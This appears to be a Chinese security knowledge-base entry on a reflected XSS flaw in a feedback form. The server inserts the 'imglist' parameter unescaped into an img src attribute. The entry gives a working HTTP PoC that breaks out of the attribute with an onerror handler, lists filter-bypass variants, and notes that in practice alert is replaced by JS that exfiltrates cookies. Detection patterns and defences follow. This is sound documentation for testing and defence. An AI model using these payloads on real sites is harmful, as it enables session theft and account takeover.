---
id: web-generic-xss-feedback-imglist-img-src-attribute-onerror
title: 反馈表单 imglist 参数服务端拼进 img src：闭合双引号注入 onerror 触发反射型 XSS
type: scenario
domain: web
path: web/generic/xss
technique: feedback-imglist-img-src-attribute-breakout-onerror
tags:
- xss
- reflected-xss
- attribute-breakout
- img-tag
- onerror
- feedback
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-17'
verification:
  verified_by: V1339
  verified_at: '2026-12-17T01:16:54+08:00'
  notes: 已对照原文与全部图片核对：反馈表单 imglist 拼入 img src，双引号闭合注入 onerror（反引号调用 alert），截图 06-08 与原文请求/回显一致；dedup 复核非同一链；原文无受影响版本信息。
url: /docs/web/generic/xss/web-generic-xss-feedback-imglist-img-src-attribute-onerror/
draft: false
kb_aliases:
- imglist XSS
- img src 属性闭合 XSS
- 反馈图片上传 XSS
- onerror 属性注入
---

## 一句话结论

问题反馈表单会把 `imglist` 参数（上传图片返回的 URI）原样拼进 `<img src="...">` 的 src 属性：把 imglist 改成 `" onerror="alert(`XSS`)"` 闭合 src 属性并注入 onerror，即可在提交反馈时触发反射型 XSS。

## 原理

- 功能点：移动端「我要反馈」页面，上传问题图片后点击提交；抓包可见 `imglist` 是刚上传图片返回的 uri 地址（形如 `,picture/2019/02/22/xxxx.jpg`）。
- 服务端把 imglist 直接拼接为 img 标签 src 属性的完整地址，未做 HTML 属性编码：`<img src="<imglist>" ...>`。
- 攻击者控制 imglist 内容，用 `"` 闭合 src 属性值，再追加 ` onerror="alert(`XSS`)"`，浏览器解析后得到 `<img src="" onerror="alert(`XSS`)" ...>`，图片加载失败触发 onerror 执行脚本。
- 反引号写法 `alert(`XSS`)` 可避开对括号的过滤并保持载荷短小（也可用普通 `alert('XSS')`）。

## 触发条件

- 提交反馈接口接收 imglist 参数并直接拼接进 HTML 的 img src 属性，未做属性转义。
- 请求中可直接篡改 imglist（服务端未校验 imglist 必须是已上传文件路径）。
- 无 CSP 禁止内联事件。

## 利用步骤

1. 在反馈页面上传一张图片后提交，抓包记录 `imglist` 参数格式及其返回的 uri。
2. 将 imglist 改为 `" onerror="alert(`XSS`)"`（URL 编码后），其余参数（feedback、type、contact 等）保持合法。
3. 提交请求，响应页面渲染 img 标签时触发 onerror 弹窗。
4. 实战把 alert 换成外带 cookie 的 JS。

## PoC

```http
POST /xxxx?q=index/feedback HTTP/1.1
Content-Type: application/x-www-form-urlencoded

type=0&feedback=hello&imglist=%22%20onerror%3D%22alert%28%60XSS%60%29%22&contact=
```

```text
# imglist 原文（URL 编码前）
" onerror="alert(`XSS`)"
# 渲染结果
<img src="" onerror="alert(`XSS`)" ...>
```

## 变体与关联

- 同类：任何 `img/VALUE` 属性位拼接用户输入且未实体编码参数点的属性逃逸，如 `web-generic-xss-img-shorttag-url-attribute-injection`、`web-generic-xss-img-attr-injection-localstorage-token-exfil`。
- 若 `"` 被过滤，可试单引号闭合（属性用单引号时）、`onerror=alert\`1\`` 无括号写法或 `&#34;` 实体绕过。
- 上传图片 uri 列表这类「看起来是服务端生成」的字段常被信任而忽略校验，应重点测试。

## 检测与防御

- 检测：对写入 HTML 属性的用户输入审计是否做属性上下文 HTML 实体编码；请求中出现 `" onerror=`、`" onfocus=` 等模式。
- 防御：输出到属性时对 `" ' < > & =` 做 HTML 实体编码，或改用 textContent/属性赋值；imglist 做服务端白名单校验（必须是系统生成的文件路径）。
